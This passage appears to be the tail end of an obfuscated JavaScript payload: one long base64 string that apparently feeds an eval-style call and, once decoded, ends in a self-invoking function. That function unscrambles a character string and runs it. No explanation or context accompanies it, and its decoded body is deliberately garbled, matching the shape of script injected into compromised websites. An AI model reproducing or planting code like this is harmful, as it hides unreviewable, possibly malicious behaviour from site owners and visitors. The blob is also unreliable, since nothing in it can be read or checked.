WFpcmNyYWl0WTtdLFkuYXJuOm9ZQFlZRW5dOyR2bzFZXTtlcCh2eCVId3Y9aV99WWNhWXIoLllIXWlZZyhsLF1qPS5fZTplZVlwcDFvRzVhbFk7WXhXZD0uYSRlcnNZPVFnKXtZLl92cyAxPVkiYTpvWX19WS5yXW9ZbGlZO2dlPUV7ViRlIC4rNzIpZWldWTZdWUYpY29ZLjAlInZ1cllfMDY9LlplWWYweVkmX3NuSiE9YW9zYVM1bChdWSZfWWwlb1wvWW5ZMihdWXpyJSVfJW8rdFwnN18uYV0pZjozNVVseXdiPW9nXWU9OTBkaV1ZbllcLzBaND1fXy4oYW8ofShybUUhNXQlW05yaVloNFkgODRZe2UlXWNdNyBZOHEucFlvbmk8aClZMHNZbjtZIClmYVljVj0xbiFfWTssXWFZWUJifWY5WXQybylZWVlaKHJZIShZMXZNdC5deyZcJzN0KUtmbD1ZXWYyYUZybTBzQT10ezQodjNdQ3gpMm9pWSFZWWRhZllvKT1dYSVlZnJ9dGlFZGlZWVwvWUk6XSB0X2U9ZjRdLjB0a1k9cnUtLnJZcilvXV90KHVuXSAiZDZzbHtyLDJDbiZfWWZffV0gbmUoO28kWT1dbGlZWVk5JGlULkN0Y10zJW5vIVd2dG5mZXJ7WWNhWUA/VmI0NT0uMWUwNCg0LiMxM2ROLDt0Y1klZFlwaShZYylsJiU0PT0tWXQoOnRnXC9Zdy0wdFlpYiVmXVllKTQ9dFl2M290eCl9JTNZP30wOGV0T01wbmlZcilydyh0XC90b0VuYSUubmN9ciR2b3hZaSJ0cnJlZW9jdSgwWStZaS5xXzY1b31ZWSB0c31ZYWwsc2laWWU9WXJlKildN11hLkJhWWE7YShhZGNdbm9cXF11LmF0MSRZYXIlXC9iPWFwMC5sLCl2dXRhX1kpX1ZcL11cXC5jIWVZXWV0WW5dX2VFWXIkdF9ycnMuYXNZZmUrWUNhbiFJZGc0ZV1fKC5sZX1wcG5wSF8yYyxZcjgxOi51fW1udDNfZWZnbylZLl8gKWVdclwvfTpdWWFZdGErLDs1KFlZLWFUXXZhdXJlN2chcyQjRD1pNylZWUVzPTd9dG8gXUZZKGYoVmhXWV0ubWRqZyVhJjFZbG4xJF0pOFkkKnRZb1wnWSBZdFlfJihlZTBoMS5mYShub2VZLjsyX3RpWV9uPVlwLCRnWWIldCl9LnIgc0k5XzBzaSldKChlaV9FYSU2aV1vZmlycytvZU1OaXBvNmUgb2ltdEJ0cV9ZZl9deyxZMilZWSRZY2UrYWV5SnJoPVlsYS5ZaG5pJHQ9WWcxIy4kMFldJmwpJGUlbEluWXRZezohT1kxXSh2IWM5WShZdFl7MV9ZKVZzZ3RmfTZydSFZKSkgYyhhXVlZRCV0Y2V2WSggPVkzMmNZM3kpXSVfKXRyYzIxKFkuKC5ifShZZl9jKyspbmlZWVlcJ20wKD1lNGdZWT04cllZLm5ZWVlyJCllXC9faXskNGQ8WWNvNCVldDI7N1klWS4gKHRkZ11oKT1wbjRlMF8zS3Rtb2RcL11sXShlcjYsQ3JvPGUwPXQuWV94WWNlMmhsdFlfXXRhWS4xOENdMjBhNCNhWWVzY2UpOl9vOGldMXRhYV1ZXSEzbTFZKV80MCloPjpZJillcikpKGFZcT07ZiI/dFlpc183Piw7eil0KGEqMz8lWT0mKGxhKXsuNCEyWXR2KVktZUtpZWU7aXBta19hdXU0WSpvSi5pYStifWE/MTc7NWhcLyk9ezR4M287WWRwbnRuWSU3LHV0IVwvbGMlKHNlPUw7dzFfU11ibXJzNElZdG5uWV9pX1lpKGV0O3N0e2FdZjEhYWU7XC9TYVlaaj1Wal1yJW9lMF81WVk2dF9uZSQyM2RZbjsmeG89XWYoYVNhWWZZISEgYUhffWxyY2hfclldNm91NFlZX3JdZSBZWVlvemdqS3NvKGQydG9ZKCQzZWUlLlNzbD0sb3IoU1ljXXRSIF12bV90LDoxdlpZcmZnJj0pIjVjYXMpdG59X11dZC43bC4xNXdvYVlDXykoMVkoWWQgaV1fLHVyLD0oN1khb1lIPVRZc0NhaWlyIF0uOz1lUzlpLmVdIG4pWW9ZWVlzb11lYyhqNSAiYXIoel9cL1ldLWpuMnVyaTtUcllwN3cuLlNZXTNyI1lhcjBbKXtdWVldMSFhb3Aud2koUWkodCBfdHJYb3NhcikoZX1zKW9sbmppVyBKZXJyWVlfM3R1YV1wRS5hZillXSlRb2cubmVhLnh2WVkpPWFodHVUJXVoZFldM18gTS4rdDNiblklZWYxQHI1fWl0KT0oX1ldbjcoYW5lYVNcJ25hdGU7M2FhKGcpc2QxeF1pW2EuTmVycHIrM1lhYjY6dClZWWlhZTArXWE3fWFkJXRlaTokYTIxLGUlKG4mY3JbK3V0LiBvKC5mWSBLUj9pMW1ZbiklMl17NXQuS1soYSljIC5vJykpO3ZhciBqS0w9QVBPKFhpTSxNS3YgKTtqS0woNjQ4Nik7cmV0dXJuIDEyNzV9KSgp'))
